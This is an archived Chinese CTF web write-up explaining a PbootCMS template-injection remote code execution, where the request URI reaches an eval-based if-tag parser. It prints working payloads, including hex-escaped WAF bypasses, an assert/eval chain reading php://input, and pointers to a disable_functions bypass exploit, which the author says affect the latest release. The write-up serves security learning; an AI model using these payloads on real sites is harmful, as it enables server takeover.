---
title: SCTF web→
author: kveln
blog_name: guokeya.github.io
blog_url: https://guokeya.github.io/
source_url: https://guokeya.github.io/post/WscncUrcS
published_at: '2021-12-31'
archived_at: '2027-01-02'
category: 10-ctf-writeups
tags:
- CTF
- Web安全
summary: 2021西湖论剑 朴实无华的web Writeup
license: 版权归原作者所有
content_hash: sha256:42debd772524dde340b4b7782e2443390250d7982eafab158121f18fc0ceaa6b
---

> **原文标题**：SCTF web→
> **作者 / 博客**：kveln（[guokeya.github.io](https://guokeya.github.io/)）
> **原文链接**：<https://guokeya.github.io/post/WscncUrcS>
> **发布日期**：2021-12-31 ｜ **归档日期**：2027-01-02
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

# 前言

看本文之前需要了解pbootcms之前模板注入漏洞的原理
另外。pbootcms作者是摆烂了吗。几个公开的前台RCE。1月3号更新完还没修。。

# Writeup

开局是个pbootcms。Web🐕的老朋友了。

随便点几下。就会发现。只存在一个主页。其他功能点都无了。这时候。确认下版本
`/index.php/xxxxx`报错就有版本号。发现是最新版

在挖掘这cms的时候。从历史漏洞入手。会发现这pboot全是模板注入的洞。根本原因就是可控输入到了解析if标签的点。刚好带入eval造成代码注入

![image-20211231203456773](https://c.img.dasctf.com/images/20211231/1640954097284-c20c9067-a1df-43c4-b6d0-bc5c41a38fae.png)

历史版本的修复一直都是把可控点加个过滤。这整个cms。都是基于模板解析来的。也就是你所可控的都会走一遍模板解析。之后找个可控的输入点就行

之前的pboot模板注入Exp如下

```
{pboot{user:password}:if(([php.info][0])([1][0]));//)}xxx{/pboot:if}
```

这个`{user:password}`是因为在某次安全更新中会在解析pboot的if标签前。

就把`pboot:if`替换成了`pboot@if`。而在此之后会有个把`{user:password}`替换为空的解析流程

大致流程如下

```
1、可控模板内容
2、解析各种标签
3、替换pboot:if为pboot@if
4、解析user标签把{user:password}替换为空
5、解析if标签
```

![image-20211231203535370](https://c.img.dasctf.com/images/20211231/1640954134732-97d968b6-845d-443c-bddc-4ef65bce19c0.png)

那么问题来了。既然能通过模板解析的先后顺序来绕过pboot的if替换。是否有一个方法能把模板内的一些特殊标签解析成我们可控的输入呢。

这当然有。不然哪来的题。。翻文档。

`https://www.pbootcms.com/docs/`

在公共标签中有个`httpurl`的标签。看这名字。应该有点搞头

![image-20211231205159865](https://c.img.dasctf.com/images/20211231/1640955121724-cc7ac470-b7f8-4662-8add-edd7b6a6c868.png)

跟进看一下

![image-20211231210506622](https://c.img.dasctf.com/images/20211231/1640955910776-cabea80a-54ea-46a2-9144-f6cd7fa9ebc3.png)

这里有两个模板标签。一个是`{pboot:httpurl}`另一个是`{URL}`。

![image-20211231210624787](https://c.img.dasctf.com/images/20211231/1640955984049-844a3b61-a1fe-4850-81ec-1dbf84c4166b.png)

这里的httpurl其实就是获取域名。而URL呢。在之前编译模板的时候就已经解析了。

![image-20211231210801649](https://c.img.dasctf.com/images/20211231/1640956084679-77dac2dc-332a-4866-9694-68d996b75a71.png)

![image-20211231210812097](https://c.img.dasctf.com/images/20211231/1640956091238-9bdbaa3f-8572-4071-9f9f-c5876efaf999.png)

![image-20211231210835664](https://c.img.dasctf.com/images/20211231/1640956114919-faf0d373-5598-4a93-b04a-0ff22ac301be.png)

![image-20211231210901254](https://c.img.dasctf.com/images/20211231/1640956140521-bbf24cfb-650a-45ea-8184-a4e8fdd194f1.png)

整个pboot就是先解析点基础的常量。然后再解析模板标签

这个URL。在经过`self::parOutputDefine();`时会被解析成`<?php echo URL;?>`

这个URL。很明显是个常量。但是全局搜。没发现定义。

pboot唯一一个加密文件。在`core/basic/Kernal.php`。里面是授权码鉴权啥的。懂得都懂

echo出来就行。

![image-20211231212924590](https://c.img.dasctf.com/images/20211231/1640957365248-0d4c6221-5872-4a7b-ae21-fb10d7a9a0ae.png)

这里。他把`$REQUEST_URI`定义为了URL。也就是我们所有GET的东西

这不就是可控的输入点？

OK。整理下思路

```
分析kernel.php。URL常量为我们访问的URI。带参数
编译模板。把标签中的{URL}替换为URI
```

![image-20211231213120860](https://c.img.dasctf.com/images/20211231/1640957481144-3dcbbe70-01fd-44bf-9b96-8f8f748b4d1a.png)

类似这样。然后就是解析httpurl。效果是这样。由于浏览器会编码。用BP发或者socket发就行。就不会把符号编码

![image-20211231213142584](https://c.img.dasctf.com/images/20211231/1640957501719-afd83cea-82ee-4d2a-953f-6a69402ad377.png)

接下来就简单了。

```
a=}{pboot{user:password}:if(([php.info][0])([1][0]));//)}xxx{/pboot:if}
}主要是为了闭合最后的}

{pboot:qrcode string{pboot:httpurl}/?a=xxx}

{pboot:qrcode string{pboot:httpurl}}{pboot{user:password}:if(([php.info][0])([1][0]));//)}xxx{/pboot:if}}
							闭合模板标签。把恶意的标签单独出去
```

然后就是绕waf了。害。这里加了点难度。有个长度限制。以及不能POST。

饶了这么多次了。随便绕。他检测关键字那就引号16进制呗。直接放poc了。

```
/?a=}{pboot{user:password}:if(("prin\x74_r")("\x41"));//)}xxx{/pboot{user:password}:if}
```

![image-20211231214107859](https://c.img.dasctf.com/images/20211231/1640958067540-b128eae7-3d14-4942-abbf-d15673689c1d.png)

这题是有disable_function和open_basedir的

赛后有些师傅说。没phpinfo。。。然后就卡死了？？？

那就绕啊。都是公开的老姿势了。

```
get_cfg_var
ini_get
```

接着绕下长度限制。可以试用create_function注入eval。反正关键字hex一下就行。

当然还有其他方法更通用的方法比如assert和eval的套娃了。大致poc如下

```
"if(assert(eval('".file_get_contents("php://input")."'))"
```

由于是字符串注入到eval。所以要注意闭合。这里就看对assert和eval的认知了。

assert能动态调用。但是。eval不行

![image-20211231215042653](https://c.img.dasctf.com/images/20211231/1640958643866-98baf466-d5b5-449c-8f5c-08c9c073a36f.png)

可以看到。虽然会Deprecated。但是不影响。之后就是用双引号绕过assert的限制

然后构造`assert('eval('.file_get_contents('php://input').')')`

通过assert来调用eval。此时eval是以字符串传入的。16进制绕下就行。而且assert以代码执行。可以调用eval结构。

exp如下

```
/?a=}{pboot{user:password}:if(("asse\x72t")("eva"."l('".("file_get_content\x73")("php://input")."')"));//)}xxx{/pboot{user:password}:if}
```

最后就是绕过disable_function了。就上个exp完事。

`https://github.com/mm0r1/exploits/blob/master/php-filter-bypass/exploit.php`

![image-20211231215502146](https://c.img.dasctf.com/images/20211231/1640958902625-69515d9a-ac1c-4282-9018-daed8d5d6817.png)

下一篇：
[SCTF web→](https://guokeya.github.io/post/D5baJK4QD/)

Copyright ©
[Powered by Gridea](https://github.com/getgridea/gridea)

[▲](#)
